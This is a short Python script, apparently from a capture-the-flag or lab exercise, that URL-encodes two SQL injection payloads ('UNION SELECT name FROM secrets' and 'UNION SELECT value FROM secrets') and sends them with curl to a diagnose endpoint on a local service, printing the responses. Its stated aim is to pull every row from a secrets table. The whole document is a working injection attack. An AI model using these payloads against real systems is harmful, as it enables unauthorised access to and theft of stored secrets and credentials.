import subprocess
import urllib.parse

# Get ALL rows from secrets table individually
tests = [
    "idonotexist' UNION SELECT name FROM secrets--",
    "idonotexist' UNION SELECT value FROM secrets--",
]

for t in tests:
    encoded = urllib.parse.quote(t, safe='')
    url = f"http://127.0.0.1:26786/api/diagnose?target={encoded}"
    result = subprocess.run(['curl', '-s', url], capture_output=True, text=True, timeout=5)
    print(f"Test: {t}")
    print(f"Response:\n{result.stdout}")
    print("=" * 60)

